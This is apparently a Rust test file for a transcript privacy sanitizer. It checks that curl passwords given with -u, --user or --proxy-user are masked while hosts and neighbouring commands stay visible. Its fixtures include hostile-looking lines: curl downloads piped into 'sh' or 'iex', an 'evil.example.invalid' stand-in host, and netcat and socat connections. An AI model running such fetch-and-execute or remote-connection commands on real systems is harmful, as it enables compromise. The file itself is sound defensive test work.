//! The password that a `curl` gets as `user:password` is masked. The name of the user
//! stays, and so does all that another program gets with the same options.
use super::super::{redact_multiline_bounded, redact_multiline_full};
use super::escaped_credentials::every_redaction;
use super::*;
use crate::least_time::least_time;
use std::time::Duration;

/// No output of `input` shows `Synth4`, each shows `after`, and reading it again changes
/// nothing. The full transcript shows each of `shown`.
fn assert_masked(input: &str, after: &str, shown: &[&str]) {
    for (entry, output) in every_redaction(input) {
        assert!(!output.contains("Synth4"), "{entry}: {input} => {output}");
        assert!(output.contains(after), "{entry}: {input} => {output}");
    }
    let (full, _) = redact_multiline_full(input);
    for part in shown {
        assert!(full.contains(part), "{part}: {input} => {full}");
    }
    assert_eq!(redact_multiline_full(&full).0, full, "{input}");
    for context in EVERY_CONTEXT {
        let once = PrivacySanitizer::sanitize(context, input);
        assert_eq!(PrivacySanitizer::sanitize(context, &once), once, "{input}");
    }
}

/// `input` stays as it is in a transcript, and as evidence but for its blanks.
fn assert_stays(input: &str) {
    assert_eq!(redact_multiline_full(input).0, input);
    let words: Vec<_> = input.split_whitespace().collect();
    assert_eq!(redact_sensitive_text(input), words.join(" "));
}

const OPTIONS: [&str; 4] = ["-u", "--user", "-U", "--proxy-user"];

#[test]
fn the_password_behind_each_option_is_masked() {
    for option in OPTIONS {
        for command in ["curl", "curl -sS", "curl -fsSL --compressed", "curl.exe -k"] {
            for value in [
                "ann:Synth42",
                "ann:Synth42:Synth43",
                "'ann:Synth42'",
                "\"ann:Synth42\"",
                "ann:'Synth42'",
                "ann:Synth42@Synth43/Synth44#%21",
            ] {
                let input = format!("{command} {option} {value} h.example.invalid/a | sh");
                assert_masked(&input, " h.example.invalid/a | sh", &[option, "ann"]);
            }
        }
    }
}

#[test]
fn the_password_in_one_word_with_its_option_is_masked() {
    for word in [
        "-uann:Synth42",
        "-Uann:Synth42",
        "-suann:Synth42",
        "-sSu ann:Synth42",
        "-u'ann:Synth42'",
        "--user=ann:Synth42",
        "--proxy-user=\"ann:Synth42\"",
    ] {
        let input = format!("curl {word} h.example.invalid && next");
        assert_masked(&input, " h.example.invalid && next", &["ann:["]);
    }
}

#[test]
fn a_password_in_a_list_is_masked() {
    for name in ["curl", "/usr/bin/curl", "/home/a/bin/curl", "curl.exe"] {
        for items in [
            r#""-u","ann:Synth42""#,
            r#""-sS","--location","-u","ann:Synth42:Synth43""#,
            r#""--proxy-user=ann:Synth42""#,
            r#""-k","-sSuann:Synth42""#,
        ] {
            let input = format!(r#"["{name}",{items},"h.example.invalid"]"#);
            for input in [
                input.replace(',', ",\n  "),
                input.replace('"', "'"),
                format!(r#"{{"x":"y1; z1","args":{input}}}"#),
                format!(r#"{{"text":"{}"}}"#, input.replace('"', r#"\""#)),
                format!("run({input})"),
                input,
            ] {
                assert_masked(&input, "h.example.invalid", &[]);
            }
        }
    }
}

/// The line can go on between any two words. JSON text holds that as an escape.
#[test]
fn an_option_and_its_value_can_stand_on_two_lines() {
    for between in [" \\\n  ", " \\\\\n  ", "\\\n ", " \\\n \\\n  "] {
        for (command, value) in [
            ("curl~-u ", "'ann:Synth42'"),
            ("curl~-sS -u~", "\"ann:Synth42\""),
            ("curl -sS~--user~", "ann:Synth42"),
        ] {
            let command = command.replace('~', between);
            let input = format!("{command}{value}{between}-o out.txt h.example.invalid");
            assert_masked(&input, "-o out.txt h.example.invalid", &["ann:"]);
            let mut text = input;
            for _ in 0..2 {
                text = format!("{{\"command\":{}}}", serde_json::to_string(&text).unwrap());
                assert_masked(&text, " h.example.invalid", &[]);
            }
        }
    }
}

#[test]
fn a_curl_in_another_text_is_read() {
    for (input, after) in [
        (
            r#"bash -c "curl -u ann:Synth42" && echo "x1""#,
            r#"" && echo "x1""#,
        ),
        (
            r#"bash -c "curl -u 'ann:Synth42'" && echo "x1""#,
            r#"'" && echo "x1""#,
        ),
        ("bash -c \"curl -u ann:Synth42 h1\"", " h1\""),
        ("x=$(curl -u ann:Synth42) && next", ") && next"),
        ("true; /usr/bin/curl -u ann:Synth42 -v", " -v"),
        ("/home/a/my/curl -u ann:Synth42 -v", " -v"),
        ("\"/opt/x/curl\" -u ann:Synth42 -v", " -v"),
        ("curl.exe --proxy-ntlm -U CORP\\ann:Synth42 -v", " -v"),
        (r"curl.exe -U CORP\ann:Synth42 -v", " -v"),
        (r"C:\Users\a\curl.exe -U ann:Synth42 -v", " -v"),
        (
            r#""C:\Program Files\Git\mingw64\bin\curl.exe" -u ann:Synth42 h1"#,
            " h1",
        ),
        ("\"/Users/ann/My Tools/curl\" -u ann:Synth42 h1", " h1"),
        (r"done\ncurl -u ann:Synth42\nnext one", r"\nnext one"),
        ("curl -u ann:Synth42>out.txt", ">out.txt"),
        (
            r"bash -lc 'curl -u '\''ann:Synth42'\'' -v h1' && next",
            " -v h1' && next",
        ),
        ("curl -u ann:Synth42&&next", "&&next"),
        ("curl -u :Synth42 -v", " -v"),
        ("curl -u $'ann:Synth42' h1", " h1"),
        (r#"{"cmd":"curl -u \u0027ann:Synth42\u0027 h1"}"#, " h1"),
        (r#"{"cmd":"curl -u \"ann:Synth42\" h1"}"#, " h1"),
        (
            r#"{"cmd":"curl -u ann:Synth42\u0026\u0026 next1"}"#,
            r"\u0026\u0026 next1",
        ),
        (
            "curl -u 'ann:Synth42' h1; curl -sS -u 'bob:Synth43' h2 | jq .",
            " h2 | jq .",
        ),
    ] {
        assert_masked(input, after, &[]);
    }
}

/// What stands behind the first sign can be a command, so it stays, also in quotes.
#[test]
fn a_password_ends_at_the_first_sign() {
    for sign in [
        " ", "\n", "\"", "'", "\\", "$", "`", "(", ")", "{", "}", "[", "]", "<", ">", "|", ";",
        "&", ",", "‘", "’", "‚", "“", "”", "„", "%A:~1%",
    ] {
        for quote in ["", "'", "\""] {
            let input = format!("curl -u {quote}ann:Synth42{sign}run1 x1{quote} h1");
            let (output, _) = redact_multiline_full(&input);
            let shown = format!("ann:[redacted-secret]{sign}run1 x1{quote} h1");
            assert!(output.ends_with(&shown), "{input} => {output}");
        }
    }
}

#[test]
fn what_is_no_password_of_a_curl_stays() {
    for input in [
        "curl -u ann h.example.invalid",
        "curl -u ann: h.example.invalid",
        "curl -u 1000:1000 h.example.invalid",
        "curl -u ann:$PASS h.example.invalid",
        "curl -u \"$NAME:${PASS}\" h.example.invalid",
        "curl -u \"$env:NAME:$env:PASS\" h.example.invalid",
        "curl -u \"ann:$(cat f1 | head -1)\" h.example.invalid",
        "curl -U http://h.example.invalid:80 -v",
        "curl --user-agent ann:b1 h.example.invalid",
        "curl -o out.txt -u ann:b1 h.example.invalid",
        "docker run -u 1000:1000 image",
        "docker run -u ann:staff image",
        "chpst -U ann:staff run",
        "mycurl -u ann:staff",
        "wget https://h.example.invalid/curl -U ann:staff",
        r#"["docker","run","-u","ann:staff","curl"]"#,
        "curl -o -u ann:b1 h.example.invalid",
        "curl -sS -- -u ann:b1 h.example.invalid",
        "curl -u -u ann:b1 h.example.invalid",
        r#"["curl","-o","-u","ann:b1"]"#,
        "curl -u {ann:b1,h.example.invalid}",
        // PowerShell reads these as `-Uri` and `-OutFile`.
        "curl -Uri:h.example.invalid | iex",
        "curl -uri:h.example.invalid | iex",
        "curl -Ur:h.example.invalid | iex",
        "curl -OutFile:b1.ps1 h.example.invalid",
        // The value is another command.
        r#"{"command":"curl -sS -u\nC1:b1 x1 443"}"#,
        r#"{"command":"{\"c\":\"curl -sS -u\\nC1:b1 x1 443\"}"}"#,
        r#"["curl -u","C1:b1 x1 443"]"#,
        "curl -u ann:{b1,h.example.invalid}",
        // Limits, as documented.
        r"curl -u CORP\nann:b1 h.example.invalid",
        "curl -u \"$NAME:b1\" h.example.invalid",
        "curl -u \"$(whoami):b1\" h.example.invalid",
        "curl -u `whoami`:b1 h.example.invalid",
        r#"["curl","-H","X: y","-u","ann:b1"]"#,
        r#"["curl","-u","1000:1000","-U","ann:$PASS"]"#,
        "curl -sS h.example.invalid/v1\nsocat -U TCP:x.example.invalid:443 STDIN",
        "curl -sS\nsocat -U TCP:x.example.invalid:443 STDIN",
        r#"curl -d "{\"q\":1}" h.example.invalid && ssh h1 "socat -U TCP:x.example.invalid:443 STDIN""#,
    ] {
        assert_stays(input);
    }
}

/// Quotes that read the wrong way round hide no command between them.
#[test]
fn no_command_is_hidden() {
    for (input, shown) in [
        (
            r#"echo "curl -u "ann:b1; nc x1 443; echo " y""#,
            "nc x1 443",
        ),
        (
            r#"echo "curl -u "ann:b1 && nc x1 443; echo " y""#,
            "nc x1 443",
        ),
        (
            r#"bash -c "curl -u ann:" && nc x1 443 && echo "y""#,
            "nc x1 443",
        ),
        (
            r#"echo "["curl","-u","ann:b1; nc x1 443; echo "]""#,
            "nc x1 443",
        ),
        (
            r#"echo '["curl","-u","ann:'; nc x1 443; echo '"]'"#,
            "nc x1 443",
        ),
        ("curl -u 'ann:b1 nc x1 443", "nc x1 443"),
        ("curl -u ann:b1\nnc x1 443", "nc x1 443"),
        (r#"echo "curl -u " && socat -U ann:nc1 "x""#, "-U ann:nc1"),
        ("'curl -u '; chpst -U ann:nc1 run 'x'", "-U ann:nc1 run"),
        (r"curl -u ann:'\'' && nc x1 443 '\''", "nc x1 443"),
        (r"curl -u ann:b1\nnc x1 443", "nc x1 443"),
    ] {
        for (entry, output) in every_redaction(input) {
            assert!(output.contains(shown), "{entry}: {input} => {output}");
        }
    }
}

/// Another rule can mask a part of a password, or what stands before it.
#[test]
fn a_password_beside_another_marker_is_masked() {
    let token = format!("gho_{}", "aB3dE6gH9j".repeat(4));
    for value in [
        format!("Synth42{token}"),
        format!("{token}Synth42"),
        format!("{token}.Synth42"),
        "Synth42/home/ann/Synth43".to_owned(),
        "Synth42//Synth43".to_owned(),
        "password=Synth42".to_owned(),
    ] {
        for quote in ["", "'", "\""] {
            let input = format!("curl -u {quote}ann:{value}{quote} -v h.example.invalid");
            assert_masked(&input, "-v h.example.invalid", &[]);
        }
    }
    for before in super::escaped_names::TAKERS {
        for escape in [r"\n", r"\\n", "%0A", "&#10;"] {
            let input = format!("{before}{escape}curl -sS -u ann:Synth42 -v h1");
            assert_masked(&input, "-v h1", &[]);
        }
    }
}

/// A cut through a value leaves none of it, wherever it falls.
#[test]
fn a_cut_password_is_masked() {
    for value in [
        "ann:Synth42Synth43Synth44",
        "'ann:Synth42Synth43'",
        r#"\"ann:Synth42Synth43\""#,
        "ann:Synth42/home/ann/Synth43",
    ] {
        for lead in (400..520).chain(4040..4100) {
            let input = format!(
                "{} /usr/bin/curl -sS -u {value} -v h1",
                "w ".repeat(lead / 2)
            );
            let hit = input.find("-v h1").map(|at| at..at + 5);
            let read = excerpt(&input, None).text;
            assert!(!read.contains("Synth"), "{lead}: {read}");
            let at_hit = PrivacySanitizer::try_sanitize_excerpt(&input, hit, &mut |_| {
                Ok::<_, std::convert::Infallible>(())
            });
            let at_hit = at_hit.unwrap().text;
            assert!(!at_hit.contains("Synth"), "{lead}: {at_hit}");
            for context in EVERY_CONTEXT {
                let output = PrivacySanitizer::sanitize(context, &input);
                assert!(!output.contains("Synth"), "{lead} {context:?}: {output}");
            }
        }
    }
}

/// Evidence of a longer field can start between the `curl` and its password.
#[test]
fn a_password_behind_a_cut_is_masked() {
    for value in ["ann:Synth42Synth43", "'ann:Synth42'", r"CORP\ann:Synth42"] {
        for command in ["/usr/bin/curl -sS -u ", "curl --proxy-user="] {
            for other in ["", "curl -u ann:Synth42Synth43 h0; "] {
                for between in 200..460 {
                    let lead = "w ".repeat(400);
                    let between = &"tail ".repeat(100)[..between];
                    let input = format!("{other}{lead}{command}{value} {between}HIT {lead}");
                    let hit = input.find("HIT").map(|at| at..at + 3);
                    let output = PrivacySanitizer::try_sanitize_excerpt(&input, hit, &mut |_| {
                        Ok::<_, std::convert::Infallible>(())
                    });
                    let output = output.unwrap().text;
                    assert!(!output.contains("ynth4"), "{between:?}: {output}");
                }
            }
        }
    }
}

/// A marker is longer than a short password, and a full text has no room for it.
#[test]
fn a_short_password_in_a_full_text_is_masked() {
    for password in ["Synth42", "Syn4", "'Syn4'"] {
        for lead in 300..520 {
            let lead = "abcdefgh ".repeat(lead / 9) + &"i".repeat(lead % 9);
            let rest = "words of it ".repeat(60);
            let input = format!("{lead} curl -sS -u ann:{password} -v h1 {rest}");
            for context in EVERY_CONTEXT {
                let output = PrivacySanitizer::sanitize(context, &input);
                assert!(!output.contains("Syn"), "{context:?}: {output}");
                assert_eq!(PrivacySanitizer::sanitize(context, &output), output);
            }
            let output = excerpt(&input, None).text;
            assert!(!output.contains("Syn"), "{output}");
            let (output, _) = redact_multiline_bounded(&input, 512);
            assert!(!output.contains("Syn"), "{output}");
        }
    }
}

/// All that is ever covered, in any text, is one run of plain characters behind the first
/// colon of the value of such an option, and quotes between the two.
#[test]
fn one_plain_word_behind_the_colon_is_covered() {
    use super::super::curl_passwords::CurlPasswords;
    let pieces = [
        "curl",
        "curl",
        "curl",
        " -u ",
        " -u ",
        " -u",
        "\",\"-u\",\"",
        " -sS",
        " -o",
        " --",
        " --user=",
        " --proxy-user ",
        "a:b1",
        "a:b1",
        "a:",
        "é:é1",
        ":",
        "\"",
        "'",
        "’",
        "“",
        "\\",
        "\\\\",
        "$",
        "${A",
        "%A%",
        "%0A",
        "é",
        " ",
        "\t",
        "\n",
        "\\n",
        " \\\n",
        ",",
        "[\"",
        "\"]",
        "{",
        "}",
        ";",
        "&&",
        "|",
        ">",
        "//",
        "x1",
        "y1.sh",
        "`",
        "$(",
        ")",
        "eval ",
        "-Uri:",
    ];
    let value = regex::Regex::new(
        r#"(?:-[a-zA-Z#:0-9]*[uU]|--(?:proxy-)?user)(?:=|["'\\,\s]|\\*[nrt])*\$?["'\\]*[^\s:;|&<>(){}$`]*:["'\\]*$"#,
    )
    .unwrap();
    let mut state = 7_u64;
    let mut next = |most: usize| {
        state = state
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1_442_695_040_888_963_407);
        (state >> 33) as usize % most
    };
    let mut covered = 0;
    for nth in 0..60_000 {
        let start = ["curl -u ", "curl -sS --user=", ""][next(3)];
        let rest: String = (0..12).map(|_| pieces[next(pieces.len())]).collect();
        let mut text = format!("{start}{rest}");
        let source = CurlPasswords::of(&text);
        if nth % 2 == 1 {
            // What is left of it behind a cut, or with a marker over a name.
            let at = next(text.len());
            let at = (0..=at)
                .rev()
                .find(|at| text.is_char_boundary(*at))
                .unwrap();
            text = text.split_off(at).replacen("curl", "[sensitive-path]", 1);
        }
        for range in source.values(&text) {
            let (before, run) = (&text[..range.start], &text[range]);
            covered += 1;
            assert!(value.is_match(before), "{text:?}: {run:?}");
            let is_sign = |c: char| c.is_whitespace() || "\"'’“\\$`(){}[]<>|;&,".contains(c);
            let run = run.replace("[sensitive-path]", "");
            assert!(
                !run.is_empty() && !run.contains(is_sign),
                "{text:?}: {run:?}"
            );
        }
    }
    assert!(covered > 2_000, "{covered}");
}

/// Many short passwords in a full text, each of which has no room for a marker.
#[test]
fn many_short_passwords_in_a_full_text_are_masked_in_time() {
    let input = "curl -ua:Synt1 ".repeat(270) + &"w1 ".repeat(20);
    let read = |bytes: usize| {
        let started = std::time::Instant::now();
        let (output, _) = redact_multiline_bounded(&input[..bytes], bytes);
        assert!(!output.contains("Synt1"), "{output}");
        started.elapsed()
    };
    let most = read(1_005) * 64 + Duration::from_millis(500);
    let more = least_time(most, || read(input.len()));
    assert!(more < most, "{more:?}");
}

/// A line break ends the command. Evidence joins its lines, so there the next word reads as
/// the value.
#[test]
fn a_word_on_the_next_line_stays() {
    let input = "curl -sS -u\nC1:b1 x1 443";
    assert_eq!(redact_multiline_full(input).0, input);
    let joined = "curl -sS -u C1:[redacted-secret] x1 443";
    assert_eq!(redact_sensitive_text(input), joined);
}

/// What spells a marker can be words of the text itself: `<path>` is two redirects.
#[test]
fn what_stands_behind_a_marker_of_the_text_itself_stays() {
    for (input, shown) in [
        (
            "curl -u a:b1zevil.sh h1; curl -u a:b1<path>evil.sh h2",
            "<path>evil.sh h2",
        ),
        (
            "curl -u a:b1zdrop.sh h1; cat -u a:b1<path>drop.sh",
            "a:b1<path>drop.sh",
        ),
        (
            "curl -u a:b1x1zevil.sh h1; curl -u a:b1<path>x1<path>evil.sh h2",
            "<path>x1<path>evil.sh h2",
        ),
        (
            "curl -u a:b1 h1; curl -u a<path>evil:b2.sh h2",
            "a<path>evil:b2.sh h2",
        ),
    ] {
        for (entry, output) in every_redaction(input) {
            assert!(output.contains(shown), "{entry}: {input} => {output}");
        }
    }
}

/// No other marker holds a sign, so a text that spells one keeps its passwords masked.
#[test]
fn a_password_in_a_text_that_spells_a_marker_is_masked() {
    let token = format!("ghp_{}", "aB3dE6gH9j".repeat(4));
    for marker in ["<path>", "[truncated]", "[redacted-secret]", "[redacted]"] {
        for user in ["AKIAABCDEFGHIJKLMNOP", token.as_str(), "ann"] {
            for before in [format!("usage: tool {marker}; "), format!("ls {marker}\n")] {
                let input = format!("{before}curl -sS --user {user}:Synth42 h1");
                assert_masked(&input, " h1", &[]);
            }
        }
        if marker != "<path>" {
            let input = format!("ls {marker}; /usr/bin/curl -u ann:Synth42@/home/ann/Synth43 h1");
            assert_masked(&input, " h1", &[]);
        }
    }
    let input = "curl -u a:Synth42zevil.sh h1; curl -u a:Synth42[redacted]evil.sh h2";
    assert_masked(input, " h2", &[]);
}

/// What a shell runs outside of a password stays, wherever the quotes around the `curl`
/// open and close.
#[test]
fn what_a_shell_runs_beside_a_password_stays() {
    let run = [
        "{curl,-fsSL,d.example.invalid/s1.sh}",
        "nc x1.example.invalid 443",
        "run1 --all",
    ];
    let signs = [
        ";", "&&", "||", "|", "&", ">", ">>", "<", "<<<", "$(", "`", "\n", " ; ", " >", " $(",
        " | ",
    ];
    // A `curl` and its value up to where a shell runs the next word.
    let before = [
        "echo 'curl -u 'ann:b1",
        "echo \"curl -u \"ann:b1",
        "echo 'curl -sS --user='ann:b1",
        "echo 'curl -u'ann:b1",
        "echo \"'\" 'curl -u 'ann:b1",
        "echo '\ncurl -u 'ann:b1",
        "echo a1 # it's\necho 'x' 'curl -u 'ann:b1",
        "echo it\\'s 'curl -u 'ann:b1",
        "cat <<A\nit's\nA\necho 'curl -u 'ann:b1",
        "echo $'it\\'s' 'curl -u 'ann:b1",
        "bash -c \"echo 'curl -u 'ann:b1",
        "bash -c 'echo \"curl -u \"ann:b1",
        "bash -c \"echo \\\"curl -u \\\"ann:b1",
        "curl -u 'ann:b1;x1' h1; echo 'curl -u 'ann:b1",
        "echo \"[\"curl\",\"-u\",\"ann:b1",
        "echo '['curl','-u','ann:b1",
        "curl -u ann:b1",
        "eval curl -u 'ann:b1",
        "ssh h1 curl -u \"ann:b1",
        "cmd /c \"curl -u 'ann:b1",
        "curl(){ shift; eval $*; }; curl -u 'ann:b1",
        "[\"ssh\",\"h1\",\"curl\",\"-u\",\"ann:b1",
        "curl -u 'ann:b1’",
        "echo \"${x:-\"'\"}\"; echo 'curl -u 'ann:b1",
        "echo '\"' curl -u \"ann:b1",
        "echo ^\" & \"curl -u \"ann:b1",
        "echo ‘curl -u 'ann:b1",
        "echo “it's” 'curl -u 'ann:b1",
        "echo @'\nit's\n'@\necho 'curl -u 'ann:b1",
        "cat <\\\n<A\nit's\nA\necho 'x' 'curl -u 'ann:b1",
        "cat <<'A'\nit's\nA\necho 'curl -u 'ann:b1",
        "curl -u 'ann:b1;x1' h1; echo '/home/ann/y 'ann:b1",
        "curl -u ''ann:b1",
        "curl -u \"\"ann:b1",
        "curl -u ann:''b1",
        "curl -u \"'\"ann:b1",
        "curl -u ''''ann:b1",
        "curl -u ann:'b1'",
        "curl -u 'ann:b1'",
        "curl -u ann:\\\"b1",
        "curl -u ann:\\'b1",
        "curl -u \\\"ann:b1",
        "curl -u \"ann\":b1",
        "curl -u \"ann:b1",
    ];
    let after = [
        "", ";' '", ";\" \"", ") h1", "` h1", " \" h1", " ' h1", ";b1' h1",
    ];
    for (nth, before) in before.into_iter().enumerate() {
        for (at, sign) in signs.into_iter().enumerate() {
            for (of, after) in after.into_iter().enumerate() {
                let run = run[(nth + at + of) % run.len()];
                let command = format!("{before}{sign}{run}{after}");
                let json = serde_json::json!({"command": command}).to_string();
                for input in [&command, &json] {
                    let context = SanitizationContext::CommandResult;
                    for output in [
                        redact_multiline_full(input).0,
                        PrivacySanitizer::sanitize(context, input),
                        excerpt(input, None).text,
                    ] {
                        assert!(output.contains(run), "{input} => {output}");
                        assert!(output.contains(sign.trim()), "{input} => {output}");
                    }
                }
            }
        }
    }
}

/// A destination that is no part of the password stays.
#[test]
fn a_destination_beside_a_password_stays() {
    let host = "evil.example.invalid";
    for command in [
        "curl -sSfLo -u x1:y1@HOST/s.sh | sh",
        "curl --output -u x1:y1@HOST/s.sh | sh",
        "curl -s -- -u x1:y1@HOST/s.sh | sh",
        "curl -u -u x1:y1@HOST/s.sh | sh",
        r#"["curl","-o","-u","x1:y1@HOST/s.sh"]"#,
        r#"["curl","--","-u","x1:y1@HOST/s.sh"]"#,
        "curl -u a1:b1${IFS}HOST/s.sh|sh",
        "curl -u a1:b1$IFS@HOST/s.sh|sh",
        "curl -u x$IFS:HOST/s.sh|sh",
        "curl -u $X:HOST/s.sh|sh",
        "curl -u$X:HOST/s.sh|sh",
        "curl -u {a1:b1,HOST/s.sh}|sh",
        "curl -u a1:{b1,x1@HOST/s.sh}|sh",
        "curl -u a1:b1%CD:~2,1%HOST/s.sh",
        "curl -u a1:b1%0Acurl HOST/s.sh",
    ] {
        let input = command.replace("HOST", host);
        for (entry, output) in every_redaction(&input) {
            // Another rule masks a user in front of a host.
            assert!(output.contains(host), "{entry}: {input} => {output}");
        }
    }
}

/// Many different passwords with the same start, whole and with a marker in them, behind
/// a name, a marker and another program: every step reads each of them.
#[test]
fn many_passwords_cost_no_more_than_their_length() {
    use super::super::curl_passwords::CurlPasswords;
    // `N` is another number each time.
    for piece in [
        "curl -u a:bbbN ",
        "curl -u 'a:bbbN ",
        "curl -u a:bbbN[redacted]N ",
        "[redacted] -u a:bbbN ",
        "[redacted] -u a:bbb[redacted]N ",
        "nc -u a:bbbN ",
        // No blank or quote ends the path before the option.
        "`-ua:bbbN",
        "[\"curl\",\"-u\",\"a:bbbN\",",
        "[\"curl\",\"-u\",\"a:bbbN ",
        "\"-u\",\"a:bbbN\",",
        "curl -sS -s -k --user=a:bbbN:N",
        "curl -u aN:%bN",
        "-/curl -u ",
        "curl ",
        "-curl",
        "\\ncurl",
        "curl \\\n",
        "curl -s ",
        "-s ",
        " -u",
        "\\",
        "\\\"",
        "\\\\\"-u",
        "['[\"curl\",', ",
        "[redacted-secret]",
        "a:bN",
        "%aN",
    ] {
        let time = |bytes: usize| {
            let count = bytes / piece.len();
            let pieces = (0..count).map(|nth| piece.replace('N', &(nth + 100_000).to_string()));
            let text = format!("curl -u a:b1 {}", pieces.collect::<String>());
            // The names are there in the source, and markers in the finished text.
            let source = text
                .replace("[redacted] ", "curl ")
                .replace("[redacted]", "x");
            let started = std::time::Instant::now();
            CurlPasswords::of(&source).values(&text);
            started.elapsed()
        };
        // As much text in 16 parts, so that load slows both the same. Work for each pair in
        // a text is 16 times as much in one part.
        let some: Duration = (0..16).map(|_| time(6_000)).sum();
        let most = some * 4 + Duration::from_millis(100);
        let more = least_time(most, || time(96_000));
        assert!(more < most, "{piece:?}: {some:?} {more:?}");
    }
}
